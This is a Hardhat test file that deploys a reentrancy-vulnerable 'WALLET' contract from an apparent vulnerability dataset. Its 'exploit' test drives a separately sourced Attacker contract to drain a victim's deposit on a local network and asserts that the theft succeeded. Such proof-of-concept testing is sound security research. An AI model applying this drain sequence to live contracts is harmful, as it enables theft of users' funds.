const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("WALLET reentrancy", function () {
  const base = "../../artifacts/contracts/dataset/reentrancy/0xcead721ef5b11f1a7b530171aab69b16c5e66b6e.sol";

  async function deployWallet() {
    const logJson = JSON.parse(fs.readFileSync(path.join(__dirname, base + "/Log.json")));
    const LogF = await ethers.getContractFactory(logJson.abi, logJson.bytecode);
    const log = await LogF.deploy();
    await log.waitForDeployment();

    const walletJson = JSON.parse(fs.readFileSync(path.join(__dirname, base + "/WALLET.json")));
    const WalletF = await ethers.getContractFactory(walletJson.abi, walletJson.bytecode);
    const wallet = await WalletF.deploy(await log.getAddress());
    await wallet.waitForDeployment();
    return wallet;
  }

  it("functional check", async function () {
    const [user] = await ethers.getSigners();
    const wallet = await deployWallet();
    const walletAddr = await wallet.getAddress();

    const depositAmount = ethers.parseEther("2");
    await (await wallet.connect(user).Put(0, { value: depositAmount })).wait();

    expect(await ethers.provider.getBalance(walletAddr)).to.equal(depositAmount);

    // Ensure now > unlockTime (unlockTime was set to the Put block timestamp).
    await network.provider.send("evm_increaseTime", [10]);
    await network.provider.send("evm_mine");

    const before = await ethers.provider.getBalance(walletAddr);
    await (await wallet.connect(user).Collect(ethers.parseEther("2"))).wait();
    const after = await ethers.provider.getBalance(walletAddr);

    expect(after).to.equal(before - ethers.parseEther("2"));
    expect(after).to.equal(0n);
  });

  it("exploit", async function () {
    const [deployer, victim, attackerOwner] = await ethers.getSigners();
    const wallet = await deployWallet();
    const walletAddr = await wallet.getAddress();

    // Victim deposits funds into the wallet.
    await (await wallet.connect(victim).Put(0, { value: ethers.parseEther("5") })).wait();

    const AttackerF = await ethers.getContractFactory(
      "contracts/llm/0xcead721ef5b11f1a7b530171aab69b16c5e66b6e_attack.sol:Attacker"
    );
    const attacker = await AttackerF.connect(attackerOwner).deploy(walletAddr);
    await attacker.waitForDeployment();
    const attackerAddr = await attacker.getAddress();

    const invest = ethers.parseEther("1");

    // Step 1: deposit in its own block so unlockTime is set in an earlier block.
    await (await attacker.connect(attackerOwner).deposit({ value: invest })).wait();

    // Step 2: advance time so that now > acc.unlockTime when Collect runs.
    await network.provider.send("evm_increaseTime", [10]);
    await network.provider.send("evm_mine");

    const walletBefore = await ethers.provider.getBalance(walletAddr);

    // Step 3: trigger the reentrant drain in a later transaction/block.
    await (await attacker.connect(attackerOwner).attack()).wait();

    const drained = await ethers.provider.getBalance(attackerAddr);
    const walletAfter = await ethers.provider.getBalance(walletAddr);

    // Attacker holds more than it invested, and wallet lost the victim's funds.
    expect(drained).to.be.greaterThan(invest);
    expect(walletAfter).to.be.lessThan(walletBefore - invest);
  });
});
